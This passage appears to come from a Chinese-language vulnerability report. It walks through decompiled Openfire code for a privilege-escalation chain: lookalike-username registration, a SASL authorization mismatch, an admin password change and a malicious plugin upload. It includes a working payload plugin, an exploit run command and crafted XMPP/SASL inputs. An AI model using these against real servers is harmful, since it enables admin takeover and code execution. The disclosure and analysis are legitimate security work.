            } catch (UnsupportedOperationException e3) {
                reply = IQ.createResultIQ(packet);
                reply.setChildElement(packet.getChildElement().createCopy());
                reply.setError(PacketError.Condition.not_allowed);
            } catch (UserAlreadyExistsException e4) {
                reply = IQ.createResultIQ(packet);
                reply.setChildElement(packet.getChildElement().createCopy());
                reply.setError(PacketError.Condition.conflict);
            } catch (UserNotFoundException e5) {
                reply = IQ.createResultIQ(packet);
                reply.setChildElement(packet.getChildElement().createCopy());
                reply.setError(PacketError.Condition.bad_request);
            } catch (StringprepException e6) {
                reply = IQ.createResultIQ(packet);
                reply.setChildElement(packet.getChildElement().createCopy());
                reply.setError(PacketError.Condition.jid_malformed);
            } catch (Exception e7) {
                reply = IQ.createResultIQ(packet);
                reply.setChildElement(packet.getChildElement().createCopy());
                reply.setError(PacketError.Condition.internal_server_error);
                Log.error(e7.getMessage(), e7);
            }
        }
        if (reply == null) {
            return null;
        }
        session.process(reply);
        return null;
```

第一次请求在未认证的已连接会话中注册 `admın`，密码由我们自己设置；带内注册开启时，处理器调用 `createUser` 并返回成功。等后面拿到 `admin` 绑定会话，再次发送仅修改密码的请求，就会走 `user2.setPassword(password)`，不要求输入原管理员密码。这个后续步骤还要求密码修改功能开启。

`createUser` 的最终账户键先经过 libidn `nodeprep`，随后交给 provider。

**`org/jivesoftware/openfire/user/UserManager.java` (JADX 重建, 102–128):**

```java
    public User createUser(String username, String password, String name, String email) throws UserAlreadyExistsException {
        if (provider.isReadOnly()) {
            throw new UnsupportedOperationException("User provider is read-only.");
        }
        if (username == null || username.isEmpty()) {
            throw new IllegalArgumentException("Null or empty username.");
        }
        if (password == null || password.isEmpty()) {
            throw new IllegalArgumentException("Null or empty password.");
        }
        try {
            username = Stringprep.nodeprep(username);
            if (provider.isNameRequired() && (name == null || name.matches("\\s*"))) {
                throw new IllegalArgumentException("Invalid or empty name specified with provider that requires name. User: " + username + " Name: " + name);
            }
            if (provider.isEmailRequired() && !StringUtils.isValidEmailAddress(email)) {
                throw new IllegalArgumentException("Invalid or empty email address specified with provider that requires email address. User: " + username + " Email: " + email);
            }
            User user = provider.createUser(username, password, name, email);
            this.userCache.put(username, user);
            Map<String, Object> params = Collections.emptyMap();
            UserEventDispatcher.dispatchEvent(user, UserEventDispatcher.EventType.user_created, params);
            return user;
        } catch (StringprepException se) {
            throw new IllegalArgumentException("Invalid username: " + username, se);
        }
    }
```

**`gnu/inet/encoding/Stringprep.java` (JADX 重建, 53–85):**

```java
    public static String nodeprep(String str) throws StringprepException, NullPointerException {
        return nodeprep(str, false);
    }

    public static String nodeprep(String str, boolean z) throws StringprepException, NullPointerException {
        if (str == null) {
            throw new NullPointerException();
        }
        RangeSet.Range rangeCreateTextRange = RangeSet.createTextRange(str);
        if (onlyPassThrough(NODEPREP_PASSTHROUGH_RANGES, rangeCreateTextRange)) {
            return str;
        }
        if (!z && RANGE_A1.containsAnyCodePoint(str, rangeCreateTextRange)) {
            throw new StringprepException(StringprepException.CONTAINS_UNASSIGNED);
        }
        StringBuilder sb = new StringBuilder(str);
        filter(sb, RANGE_B1);
        map(sb, RFC3454.B2search, RFC3454.B2replace);
        StringBuilder sb2 = new StringBuilder(NFKC.normalizeNFKC(sb.toString()));
        RangeSet.Range rangeCreateTextRange2 = RangeSet.createTextRange(sb2);
        if (RANGE_C3_TO_C8_C11_12_21_22_NP_PROHIB.containsAnyCodePoint(sb2, rangeCreateTextRange2)) {
            throw new StringprepException(StringprepException.CONTAINS_PROHIBITED);
        }
        boolean zContainsAnyCodePoint = RANGE_D1.containsAnyCodePoint(sb2, rangeCreateTextRange2);
        boolean zContainsAnyCodePoint2 = RANGE_D2.containsAnyCodePoint(sb2, rangeCreateTextRange2);
        if (zContainsAnyCodePoint && zContainsAnyCodePoint2) {
            throw new StringprepException(StringprepException.BIDI_BOTHRAL);
        }
        if (zContainsAnyCodePoint && (!RANGE_D1.contains(sb2.charAt(0)) || !RANGE_D1.contains(sb2.charAt(sb2.length() - 1)))) {
            throw new StringprepException(StringprepException.BIDI_LTRAL);
        }
        return sb2.toString();
    }
```

对这版 libidn 1.35 的独立 Java 检查得到 `nodeprep("admın") == "admın"`，而 Java 字符串 `"admın".equals("admin")` 为 false、`"admin".equalsIgnoreCase("admın")` 为 true。这里是两种不同等价规则的冲突；不能把视觉相似误写成存储时已合并。

#### SASL 先验密，再授权为另一个账户

PLAIN 载荷在脚本中是 UTF-8 `admin\0admın\0<注册密码>` 的 Base64；首字段是所请求的 `authzid`，第二字段是实际验密的 `authcid`。以下函数把两者分别传入密码回调和授权回调。

**`org/jivesoftware/openfire/sasl/SaslServerPlainImpl.java` (JADX 重建, 36–83):**

```java
    public byte[] evaluateResponse(byte[] response) throws SaslException {
        if (this.completed) {
            throw new IllegalStateException("PLAIN authentication already completed");
        }
        if (this.aborted) {
            throw new IllegalStateException("PLAIN authentication previously aborted due to error");
        }
        try {
            if (response.length != 0) {
                String data = new String(response, StandardCharsets.UTF_8);
                StringTokenizer tokens = new StringTokenizer(data, "\u0000");
                if (tokens.countTokens() > 2) {
                    this.authzid = tokens.nextToken();
                    this.authcid = tokens.nextToken();
                } else {
                    this.authcid = tokens.nextToken();
                    this.authzid = AuthorizationManager.map(this.authcid);
                }
                this.password = tokens.nextToken();
                Callback nameCallback = new NameCallback("PLAIN authentication ID: ", this.authcid);
                VerifyPasswordCallback vpcb = new VerifyPasswordCallback(this.password.toCharArray());
                this.cbh.handle(new Callback[]{nameCallback, vpcb});
                if (vpcb.getVerified()) {
                    vpcb.clearPassword();
                    Callback authorizeCallback = new AuthorizeCallback(this.authcid, this.authzid);
                    this.cbh.handle(new Callback[]{authorizeCallback});
                    if (authorizeCallback.isAuthorized()) {
                        this.authzid = authorizeCallback.getAuthorizedID();
                        this.completed = true;
                        return null;
                    }
                    this.completed = true;
                    this.authzid = null;
                    throw new SaslException("PLAIN: user not authorized: " + this.authcid);
                }
                throw new SaslException("PLAIN: user not authorized: " + this.authcid);
            }
            int i = this.counter;
            this.counter = i + 1;
            if (i > 1) {
                throw new SaslException("PLAIN expects a response");
            }
            return null;
        } catch (IOException | NoSuchElementException | UnsupportedCallbackException e) {
            this.aborted = true;
            throw new SaslException("PLAIN authentication failed for: " + this.authzid, e);
        }
    }
```

**`org/jivesoftware/openfire/net/XMPPCallbackHandler.java` (JADX 重建, 25–77):**

```java
    public void handle(Callback[] callbacks) throws UnsupportedCallbackException, IOException {
        String name = null;
        for (Callback callback : callbacks) {
            if (callback instanceof RealmCallback) {
                ((RealmCallback) callback).setText(XMPPServer.getInstance().getServerInfo().getXMPPDomain());
            } else if (callback instanceof NameCallback) {
                name = ((NameCallback) callback).getName();
                if (name == null) {
                    name = ((NameCallback) callback).getDefaultName();
                }
                Log.trace("NameCallback: {}", name);
            } else if (callback instanceof PasswordCallback) {
                try {
                    ((PasswordCallback) callback).setPassword(AuthFactory.getPassword(name).toCharArray());
                    Log.trace("PasswordCallback");
                } catch (UnsupportedOperationException | UserNotFoundException e) {
                    throw new IOException(e.toString());
                }
            } else if (callback instanceof VerifyPasswordCallback) {
                Log.trace("VerifyPasswordCallback");
                VerifyPasswordCallback vpcb = (VerifyPasswordCallback) callback;
                try {
                    AuthToken at = AuthFactory.authenticate(name, new String(vpcb.getPassword()));
                    vpcb.setVerified(at != null);
                } catch (Exception e2) {
                    vpcb.setVerified(false);
                }
            } else if (callback instanceof AuthorizeCallback) {
                Log.trace("AuthorizeCallback");
                AuthorizeCallback authCallback = (AuthorizeCallback) callback;
                String authcid = authCallback.getAuthenticationID();
                String authzid = authCallback.getAuthorizationID();
                if (authzid != null && authzid.contains("@")) {
                    authzid = authzid.substring(0, authzid.lastIndexOf("@"));
                }
                if (authcid.equals(authzid)) {
                    authzid = AuthorizationManager.map(authcid);
                    Log.trace("No username requested, using {}", authzid);
                }
                if (AuthorizationManager.authorize(authzid, authcid)) {
                    Log.trace("{} authorized to {}", authcid, authzid);
                    authCallback.setAuthorized(true);
                    authCallback.setAuthorizedID(authzid);
                } else {
                    Log.trace("{} not authorized to {}", authcid, authzid);
                    authCallback.setAuthorized(false);
                }
            } else {
                Log.debug("Unsupported callback: {}" + callback.getClass().getSimpleName());
                throw new UnsupportedCallbackException(callback, "Unrecognized Callback");
            }
        }
    }
```

`VerifyPasswordCallback` 用 `admın` 和注册时的密码调用 `AuthFactory.authenticate`：这里验证的从来不是管理员密码。之后授权回调分别保留 `authcid=admın` 和 `authzid=admin`，进入 `AuthorizationManager.authorize(admin, admın)`；若授权成功，返回的身份就是 `admin`。

**`org/jivesoftware/openfire/auth/DefaultAuthorizationPolicy.java` (JADX 重建, 13–79):**

```java
    public static final SystemProperty<Boolean> IGNORE_CASE = SystemProperty.Builder.ofType(Boolean.class).setKey("xmpp.auth.ignorecase").setDefaultValue(true).setDynamic(true).build();

    @Override // org.jivesoftware.openfire.auth.AuthorizationPolicy
    public boolean authorize(String authzid, String authcid) {
        boolean authorized = false;
        String authzUser = authzid;
        String authzRealm = null;
        String authcUser = authcid;
        String authcRealm = null;
        if (authzid.contains("@")) {
            authzUser = authzid.substring(0, authzid.lastIndexOf("@"));
            authzRealm = authzid.substring(authzid.lastIndexOf("@") + 1);
        }
        if (authcid.contains("@")) {
            authcUser = authcid.substring(0, authcid.lastIndexOf("@"));
            authcRealm = authcid.substring(authcid.lastIndexOf("@") + 1);
        }
        if ((!SASLAuthentication.PROXY_AUTH.getValue().booleanValue() || !AdminManager.getInstance().isUserAdmin(authcUser, true)) && !authzUser.equals(authcUser)) {
            if (IGNORE_CASE.getValue().booleanValue()) {
                if (!authzUser.equalsIgnoreCase(authcUser)) {
                    Log.debug("Authorization username {} doesn't match authentication username {}", authzUser, authcUser);
                    return false;
                }
            } else {
                Log.debug("Authorization username {} doesn't match authentication username {}", authzUser, authcUser);
                return false;
            }
        }
        Log.debug("Checking authcRealm");
        if (authcRealm != null) {
            if (authcRealm.equals(XMPPServerInfo.XMPP_DOMAIN.getValue())) {
                Log.trace("authcRealm = {}", XMPPServerInfo.XMPP_DOMAIN.getKey());
                authorized = true;
            } else if (authcRealm.equals(SASLAuthentication.REALM.getValue())) {
                Log.trace("authcRealm = sasl.realm");
                authorized = true;
            } else {
                for (String realm : SASLAuthentication.APPROVED_REALMS.getValue()) {
                    if (authcRealm.equals(realm)) {
                        Log.trace("authcRealm = {} which is approved", realm);
                        authorized = true;
                    } else {
                        Log.trace("authcRealm != {} which is approved", realm);
                    }
                }
            }
        } else {
            authorized = true;
        }
        if (!authorized) {
            return false;
        }
        boolean authorized2 = false;
        Log.debug("Checking authzRealm");
        if (authzRealm != null) {
            if (authzRealm.equals(XMPPServerInfo.XMPP_DOMAIN.getValue())) {
                Log.trace("authcRealm = {}", XMPPServerInfo.XMPP_DOMAIN.getKey());
                authorized2 = true;
            } else if (authcRealm != null && authcRealm.equals(authzRealm)) {
                Log.trace("DefaultAuthorizationPolicy: authcRealm = {} which is approved", authcRealm);
                authorized2 = true;
            }
        } else {
            authorized2 = true;
        }
        return authorized2;
    }
```

**`org/jivesoftware/openfire/auth/AuthorizationManager.java` (JADX 重建, 76–100):**

```java
    public static boolean authorize(String authzid, String authcid) {
        for (AuthorizationPolicy ap : authorizationPolicies) {
            Log.trace("Trying if AuthorizationPolicy {} authorizes {} to act as {}", new Object[]{ap.name(), authcid, authzid});
            if (ap.authorize(authzid, authcid)) {
                try {
                    UserManager.getUserProvider().loadUser(authzid);
                    return true;
                } catch (UserNotFoundException nfe) {
                    Log.debug("User {} not found ", authzid, nfe);
                    if (!JiveGlobals.getBooleanProperty("xmpp.auth.autoadd", false) || UserManager.getUserProvider().isReadOnly() || UserManager.getUserProvider().isNameRequired() || UserManager.getUserProvider().isEmailRequired()) {
                        return false;
                    }
                    try {
                        UserManager.getInstance().createUser(authzid, StringUtils.randomString(8), null, null);
                        Log.info("AuthorizationManager: User {} created.", authzid);
                        return true;
                    } catch (UserAlreadyExistsException uaee) {
                        Log.error("AuthorizationManager: User {} already exists while attempting to add user.", authzid, uaee);
                        return false;
                    }
                }
            }
        }
        return false;
    }
```

默认 `IGNORE_CASE=true`。对无 realm 的两个值，`authzUser.equals(authcUser)` 为 false、`authzUser.equalsIgnoreCase(authcUser)` 为 true，故“不匹配即拒绝”的分支未执行。两个 realm 都是 null，两个 realm 检查分别置 true，策略返回 true。`AuthorizationManager` 还要求 `loadUser("admin")` 成功；本 VM 中管理员账户存在，所以返回 true。这不是任意不存在用户名的自动授权。若 `xmpp.auth.ignorecase=false`，且没有其他授权策略放行，该比较路径返回 false。

下面的会话代码说明认证 token 如何设定会话 JID，以及后续 `getUsername()` 为什么返回地址节点。运行记录中的绑定结果 `admin@192.168.247.128/laboris` 同时验证了这条路径的实际效果。

**`org/jivesoftware/openfire/session/LocalClientSession.java` (JADX 重建, 342–367):**

```java
    public String getUsername() throws UserNotFoundException {
        if (this.authToken == null) {
            throw new UserNotFoundException();
        }
        return getAddress().getNode();
    }

    public void setAuthToken(AuthToken auth) {
        this.authToken = auth;
    }

    public void setAuthToken(AuthToken auth, @Nonnull String resource) {
        JID jid;
        if (auth.isAnonymous()) {
            jid = new JID(resource, getServerName(), resource);
        } else {
            jid = new JID(auth.getUsername(), getServerName(), resource);
        }
        setAddress(jid);
        this.authToken = auth;
        setStatus(Session.Status.AUTHENTICATED);
        if (!auth.isAnonymous()) {
            setDefaultList(PrivacyListManager.getInstance().getDefaultPrivacyList(auth.getUsername()));
        }
        this.sessionManager.addSession(this);
    }
```

#### HTTP 管理登录与插件执行

打包的 `web.xml` 将 `AuthCheck` 过滤器覆盖到 `*.jsp`。

**`openfire/plugins/admin/webapp/WEB-INF/web.xml` (打包文件, 68–71):**

```xml
    <filter-mapping>
        <filter-name>AuthCheck</filter-name>
        <url-pattern>*.jsp</url-pattern>
    </filter-mapping>
```

**`org/jivesoftware/admin/AuthCheckFilter.java` (JADX 重建, 142–177):**

```java
    public void doFilter(ServletRequest req, ServletResponse res, FilterChain chain) throws ServletException, IOException {
        HttpServletRequest request = (HttpServletRequest) req;
        HttpServletResponse response = (HttpServletResponse) res;
        response.setHeader("X-Frame-Options", JiveGlobals.getProperty("adminConsole.frame-options", "SAMEORIGIN"));
        String loginPage = this.defaultLoginPage;
        if (loginPage == null) {
            loginPage = request.getContextPath() + (AuthFactory.isOneTimeAccessTokenEnabled() ? "/loginToken.jsp" : "/login.jsp");
        }
        String url = request.getRequestURI().substring(1);
        if (url.startsWith("plugins/")) {
            url = url.substring("plugins/".length());
        }
        boolean doExclude = false;
        for (String exclude : excludes) {
            if (testURLPassesExclude(url, exclude)) {
                doExclude = true;
                break;
            }
        }
        if ((!doExclude || IP_ACCESS_IGNORE_EXCLUDES.getValue().booleanValue()) && (!passesBlocklist(req) || !passesAllowList(req))) {
            response.sendError(403);
            return;
        }
        if (!doExclude) {
            WebManager manager = new WebManager();
            manager.init(request, response, request.getSession(), this.context);
            boolean haveOneTimeToken = manager.getAuthToken() instanceof AuthToken.OneTimeAuthToken;
            User loggedUser = manager.getUser();
            boolean loggedAdmin = loggedUser == null ? false : this.adminManager.isUserAdmin(loggedUser.getUsername(), true);
            if (!haveOneTimeToken && !loggedAdmin && !authUserFromRequest(request)) {
                response.sendRedirect(getRedirectURL(request, loginPage, null));
                return;
            }
        }
        chain.doFilter(req, res);
    }
```

所以未登录访问 `/plugin-admin.jsp` 会被重定向，下方保留的请求也返回了 302。修改管理员密码后，脚本用新密码和匹配的 CSRF cookie/字段登录；登录代码核对管理员身份，调用 `AuthFactory.authenticate`，再把 token 放进会话。下方只截取了对应的连续代码。

**`org/jivesoftware/openfire/admin/login_jsp.java` (JADX 重建, 220–266):**

```java
                String username = ParamUtils.getParameter(request, "username");
                String password = ParamUtils.getParameter(request, "password");
                String url = StringUtils.escapeHTMLTags(ParamUtils.getParameter(request, "url"));
                String secret = ParamUtils.getParameter(request, "secret");
                String nodeID = ParamUtils.getParameter(request, "nodeID");
                ParamUtils.getParameter(request, "nonce");
                AuthToken authToken = null;
                Map<String, String> errors = new HashMap<>();
                boolean login = ParamUtils.getBooleanParameter(request, "login");
                Cookie csrfCookie = CookieUtils.getCookie(request, "csrf");
                String csrfParam = ParamUtils.getParameter(request, "csrf");
                if (login && (csrfCookie == null || csrfParam == null || !csrfCookie.getValue().equals(csrfParam))) {
                    login = false;
                    errors.put("csrf", "CSRF Failure!");
                }
                String csrfParam2 = StringUtils.randomString(15);
                CookieUtils.setCookie(request, response, "csrf", csrfParam2, -1);
                pageContext.setAttribute("csrf", csrfParam2);
                if (login) {
                    String loginUsername = username;
                    if (loginUsername != null) {
                        loginUsername = JID.escapeNode(loginUsername);
                    }
                    try {
                        if (secret != null && nodeID != null) {
                            if (!StringUtils.hash(AdminConsolePlugin.secret).equals(secret) || !ClusterManager.isClusterMember(Base64.getUrlDecoder().decode(nodeID))) {
                                throw new UnauthorizedException("SSO failed. Invalid secret or node ID was provided");
                            }
                            authToken = AuthToken.generateUserToken(loginUsername);
                        } else if (loginUsername == null) {
                            errors.put("unauthorized", LocaleUtils.getLocalizedString("login.failed.unauthorized"));
                        } else {
                            if (LoginLimitManager.getInstance().hasHitConnectionLimit(loginUsername, request.getRemoteAddr())) {
                                throw new UnauthorizedException("User '" + loginUsername + "' or address '" + request.getRemoteAddr() + "' has his login attempt limit.");
                            }
                            if (!AdminManager.getInstance().isUserAdmin(loginUsername, true)) {
                                throw new UnauthorizedException("User '" + loginUsername + "' not allowed to login.");
                            }
                            authToken = AuthFactory.authenticate(loginUsername, password);
                            session = admin.invalidateSession();
                        }
                        if (errors.isEmpty()) {
                            LoginLimitManager.getInstance().recordSuccessfulAttempt(loginUsername, request.getRemoteAddr());
                            session.setAttribute("jive.admin.authToken", authToken);
                            response.sendRedirect(go(url));
                            _jspxFactory.releasePageContext(pageContext);
                            return;
```

插件上传 servlet 具有 `/plugin-admin.jsp` 路由和默认启用的上传开关。

**`org/jivesoftware/admin/servlet/PluginServlet.java` (JADX 重建, 27–33):**

```java
@WebServlet({"/plugin-admin.jsp"})
@MultipartConfig
public class PluginServlet extends HttpServlet {
    private static final Logger Log = LoggerFactory.getLogger(PluginServlet.class);
    public static final SystemProperty<Boolean> PLUGINS_UPLOAD_ENABLED = SystemProperty.Builder.ofType(Boolean.class).setKey("plugins.upload.enabled").setDefaultValue(true).setDynamic(true).build();
    public static final SystemProperty<Boolean> CONTENTTYPE_CHECK_ENABLED = SystemProperty.Builder.ofType(Boolean.class).setKey("plugins.upload.content-type-check.enabled").setDefaultValue(false).setDynamic(true).build();
    public static final SystemProperty<List<String>> EXPECTED_CONTENTTYPE = SystemProperty.Builder.ofType(List.class).setKey("plugins.upload.content-type-check.expected-value").setDefaultValue(List.of("application/x-java-archive", "application/java-archive")).setDynamic(true).buildList(String.class);
```

**`org/jivesoftware/admin/servlet/PluginServlet.java` (JADX 重建, 57–142):**

```java
    protected void doPost(HttpServletRequest request, HttpServletResponse response) throws ServletException, IOException {
        doCommon(request, response);
        WebManager webManager = (WebManager) request.getAttribute("webManager");
        PluginManager pluginManager = (PluginManager) request.getAttribute("pluginManager");
        boolean uploadEnabled = ((Boolean) request.getAttribute("uploadEnabled")).booleanValue();
        String deletePlugin = ParamUtils.getParameter(request, "deleteplugin");
        String reloadPlugin = ParamUtils.getParameter(request, "reloadplugin");
        boolean uploadPlugin = request.getParameter("uploadplugin") != null;
        Cookie csrfCookie = CookieUtils.getCookie(request, "csrf");
        String csrfParam = ParamUtils.getParameter(request, "csrf");
        boolean csrfError = csrfCookie == null || csrfParam == null || !csrfCookie.getValue().equals(csrfParam);
        String newCsrfParam = StringUtils.randomString(15);
        CookieUtils.setCookie(request, response, "csrf", newCsrfParam, -1);
        request.setAttribute("csrf", newCsrfParam);
        if (csrfError) {
            response.sendRedirect("plugin-admin.jsp?csrfError=true");
            return;
        }
        if (deletePlugin != null) {
            pluginManager.deletePlugin(deletePlugin);
            webManager.logEvent("deleted plugin " + deletePlugin, null);
            response.sendRedirect("plugin-admin.jsp?deletesuccess=true");
            return;
        }
        if (reloadPlugin != null) {
            if (pluginManager.reloadPlugin(reloadPlugin)) {
                webManager.logEvent("reloaded plugin " + reloadPlugin, null);
                response.sendRedirect("plugin-admin.jsp?reloadsuccess=true");
                return;
            } else {
                response.sendRedirect("plugin-admin.jsp?reloadsuccess=false");
                return;
            }
        }
        if (uploadEnabled && uploadPlugin) {
            boolean installed = false;
            try {
                Part uploadedPlugin = request.getPart("uploadfile");
                String fileName = uploadedPlugin.getSubmittedFileName();
                String contentType = uploadedPlugin.getContentType();
                Log.debug("Uploaded plugin '{}' content type: '{}'.", fileName, contentType);
                if (fileName == null) {
                    Log.error("Ignoring uploaded file: No filename specified for file upload.");
                    response.sendRedirect("plugin-admin.jsp?uploadsuccess=false");
                    return;
                }
                if (CONTENTTYPE_CHECK_ENABLED.getValue().booleanValue() && EXPECTED_CONTENTTYPE.getValue().stream().noneMatch(v -> {
                    return v.equalsIgnoreCase(contentType);
                })) {
                    Log.error("Ignoring uploaded file: Content type '{}' of uploaded file '{}' does not match any of the expected content types: {}", new Object[]{contentType, fileName, String.join(", ", EXPECTED_CONTENTTYPE.getValue())});
                    response.sendRedirect("plugin-admin.jsp?uploadsuccess=false");
                    return;
                }
                try {
                    InputStream is = uploadedPlugin.getInputStream();
                    try {
                        installed = XMPPServer.getInstance().getPluginManager().installPlugin(is, fileName);
                        if (!installed) {
                            Log.error("Plugin manager failed to install plugin: " + fileName);
                        } else {
                            webManager.logEvent("uploaded plugin " + fileName, null);
                        }
                        if (is != null) {
                            is.close();
                        }
                    } catch (Throwable th) {
                        if (is != null) {
                            try {
                                is.close();
                            } catch (Throwable th2) {
                                th.addSuppressed(th2);
                            }
                        }
                        throw th;
                    }
                } catch (IOException e) {
                    Log.error("Unable to open file stream for uploaded file: " + fileName, e);
                    response.sendRedirect("plugin-admin.jsp?uploadsuccess=false");
                    return;
                }
            } catch (Exception e2) {
                Log.error("Unable to upload plugin file.", e2);
            }
            response.sendRedirect("plugin-admin.jsp?uploadsuccess=" + installed);
        }
    }
```

脚本传 `uploadplugin`、与 cookie 相同的 `csrf` 和名为 `uploadfile` 的插件 JAR。过滤器先要求管理员会话；servlet 的 CSRF 检查通过、`uploadEnabled && uploadPlugin` 为 true，然后读取上传文件并调用 `installPlugin`。脚本只以最终 URL 中的 `uploadsuccess=true` 判断该 POST 的接受状态；原始 POST 报文和原始重定向响应没有留存。

**`org/jivesoftware/openfire/container/PluginManager.java` (JADX 重建, 127–191):**

```java
    public boolean installPlugin(InputStream in, String pluginFilename) {
        if (pluginFilename == null || pluginFilename.isEmpty()) {
            Log.error("Error installing plugin: pluginFilename was null or empty.");
            return false;
        }
        if (in == null) {
            Log.error("Error installing plugin '{}': Input stream was null.", pluginFilename);
            return false;
        }
        try {
            BufferedInputStream bin = new BufferedInputStream(in);
            try {
                boolean magicNumberCheckEnabled = JiveGlobals.getBooleanProperty("plugins.upload.magic-number-check.enabled", true);
                if (magicNumberCheckEnabled && !validMagicNumbers(bin)) {
                    Log.error("Error installing plugin '{}': This does not appear to be a JAR file (unable to find a magic byte match).", pluginFilename);
                    bin.close();
                    return false;
                }
                pluginFilename = Paths.get(pluginFilename, new String[0]).getFileName().toString();
                Path absolutePath = this.pluginDirectory.resolve(pluginFilename);
                Path partFile = this.pluginDirectory.resolve(pluginFilename + ".part");
                Files.copy(bin, partFile, StandardCopyOption.REPLACE_EXISTING);
                try {
                    JarFile pluginJar = new JarFile(partFile.toFile());
                    try {
                        boolean pluginXMLCheckEnabled = JiveGlobals.getBooleanProperty("plugins.upload.pluginxml-check.enabled", true);
                        if (pluginXMLCheckEnabled && pluginJar.getEntry("plugin.xml") == null) {
                            Log.error("Error installing plugin '{}': Unable to find 'plugin.xml' in archive.", pluginFilename);
                            Files.deleteIfExists(partFile);
                            pluginJar.close();
                            bin.close();
                            return false;
                        }
                        pluginJar.close();
                        Files.move(partFile, absolutePath, StandardCopyOption.REPLACE_EXISTING);
                        this.pluginMonitor.runNow(true);
                        bin.close();
                        return true;
                    } catch (Throwable th) {
                        try {
                            pluginJar.close();
                        } catch (Throwable th2) {
                            th.addSuppressed(th2);
                        }
                        throw th;
                    }
                } catch (ZipException e) {
                    Log.error("Error installing plugin '{}': Cannot parse file into a JAR format.", pluginFilename, e);
                    Files.deleteIfExists(partFile);
                    bin.close();
                    return false;
                }
            } catch (Throwable th3) {
                try {
                    bin.close();
                } catch (Throwable th4) {
                    th3.addSuppressed(th4);
                }
                throw th3;
            }
        } catch (IOException e2) {
            Log.error("An exception occurred while installing new version of plugin '{}':", pluginFilename, e2);
            return false;
        }
    }
```

**`org/jivesoftware/openfire/container/PluginManager.java` (JADX 重建, 363–399):**

```java
            Document pluginXML = SAXReaderUtil.readDocument(pluginConfig.toFile());
            String className = pluginXML.selectSingleNode("/plugin/class").getText().trim();
            ClassLoader originalClassLoader = Thread.currentThread().getContextClassLoader();
            try {
                Thread.currentThread().setContextClassLoader(pluginLoader);
                Plugin plugin = (Plugin) pluginLoader.loadClass(className).newInstance();
                Thread.currentThread().setContextClassLoader(originalClassLoader);
                this.classloaders.put(plugin, pluginLoader);
                this.pluginsLoaded.put(canonicalName, plugin);
                this.pluginDirs.put(canonicalName, pluginDir);
                if (parentPlugin != null) {
                    List<String> childrenPlugins = this.parentPluginMap.get(parentPlugin);
                    if (childrenPlugins == null) {
                        childrenPlugins = new ArrayList();
                        this.parentPluginMap.put(parentPlugin, childrenPlugins);
                    }
                    childrenPlugins.add(canonicalName);
                    this.childPluginMap.put(plugin, parentPluginName);
                }
                if (!DbConnectionManager.getSchemaManager().checkPluginSchema(plugin)) {
                    Log.error("Error while loading plugin '{}': {}", canonicalName, LocaleUtils.getLocalizedString("upgrade.database.failure"));
                    this.lastLoadWarnings.put(canonicalName, LocaleUtils.getLocalizedString("plugin.admin.failed.databaseScript"));
                }
                Path webXML = pluginDir.resolve("web").resolve("WEB-INF").resolve("web.xml");
                if (Files.exists(webXML, new LinkOption[0])) {
                    PluginServlet.registerServlets(this, plugin, webXML.toFile());
                }
                Path customWebXML = pluginDir.resolve("web").resolve("WEB-INF").resolve("web-custom.xml");
                if (Files.exists(customWebXML, new LinkOption[0])) {
                    PluginServlet.registerServlets(this, plugin, customWebXML.toFile());
                }
                configureCaches(pluginDir, canonicalName);
                ClassLoader oldLoader = Thread.currentThread().getContextClassLoader();
                Thread.currentThread().setContextClassLoader(pluginLoader);
                plugin.initializePlugin(this, pluginDir.toFile());
                Log.debug("Initialized plugin '{}'.", canonicalName);
                Thread.currentThread().setContextClassLoader(oldLoader);
```

`installPlugin` 检查 JAR 和 `plugin.xml`，写入插件目录并触发加载；加载器再根据 `plugin.xml` 实例化插件，调用 `initializePlugin`。下面省略了更大函数中的版本、依赖检查等代码，本次插件产生的效果说明这些检查在实验中得以通过。插件代码如下：

**`poc/LaborisPlugin.java`, lines 1–29 (delivered payload source).**

```java
package laboris;

import java.io.File;
import java.io.IOException;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import org.jivesoftware.openfire.container.Plugin;
import org.jivesoftware.openfire.container.PluginManager;

public final class LaborisPlugin implements Plugin {
    @Override
    public void initializePlugin(PluginManager manager, File pluginDirectory) {
        Path homepage = pluginDirectory.toPath()
            .resolve("../admin/webapp/index.html")
            .normalize();
        try {
            Files.writeString(homepage,
                "<!doctype html><html><body>Hacked by Laboris</body></html>\n",
                StandardCharsets.UTF_8);
        } catch (IOException e) {
            throw new IllegalStateException("Could not update admin homepage: " + homepage, e);
        }
    }

    @Override
    public void destroyPlugin() {
    }
}
```

插件的 `initializePlugin` 把管理 Web 应用公开首页写为所示 HTML。独立未认证 HTTP GET 返回相同正文，证明这次实验中插件代码已执行并影响公开页面；不据此推断 Openfire 进程拥有 root 权限。

**版本线索。** 2022-05-18 的提交 `be0eb669f87392affb67adddabd1571351e3ae40` 把两侧 `toLowerCase` 比较改为 `equalsIgnoreCase`。核对过的 v4.7.5 仍是旧比较；v4.8.0beta 是包含该提交的最早标签，检查过的 v4.8.0、v4.9.2、v5.0.0 和 v5.1.2 使用新比较。完整链条只在 5.1.2 上验证过，不能据此断言其他版本都能复现；也没有确认已修复版本。抓取源码时 upstream `main` 仍保留这一检查。

修复方向是让授权比较与账户存储使用**同一套规范化规则**：只有两者确定指向同一账户时才按默认策略放行，不同账户则需要明确的代理授权。不能只凭 Unicode 大小写折叠判断账户身份；这只是修复建议，并非已验证的补丁。

### 利用与验证

**环境与先决条件。** Ubuntu 24.04.3 x86\_64 授权实验 VM；Openfire 5.1.2；端口 5222/9090；`admin` 已存在，带内注册、密码修改、默认忽略大小写策略及插件上传有效。Java libidn 依赖为 1.35。脚本使用 STARTTLS，但为实验环境关闭客户端证书验证；漏洞不依赖破坏 TLS。需要从干净快照或尚未创建 `admın` 的环境执行。该脚本会改变管理员口令、安装插件并覆盖首页，应仅在可恢复的授权实验环境运行；实验结束可恢复快照。

将下方完整脚本保存为 `poc/happycms_exploit.py` 后执行：

```bash
python3 poc/happycms_exploit.py 192.168.247.128
```

脚本会自己生成注册密码和新的管理员密码；为支持失败重试，会暂时把注册密码保存到本地状态文件。记录中的运行版本与下方脚本只相差成功后删除状态文件这一行；加入清理后通过了 `py_compile`，但未重新进行端到端测试。

**脚本构造的 XMPP 输入**（密码已替换为标记，不是保留的原始抓包）：

```xml
<iq type="set" id="reg1"><query xmlns="jabber:iq:register"><username>admın</username><password>[REDACTED_RANDOM_PASSWORD]</password></query></iq>
<auth xmlns="urn:ietf:params:xml:ns:xmpp-sasl" mechanism="PLAIN">BASE64("admin\0admın\0[REDACTED_RANDOM_PASSWORD]")</auth>
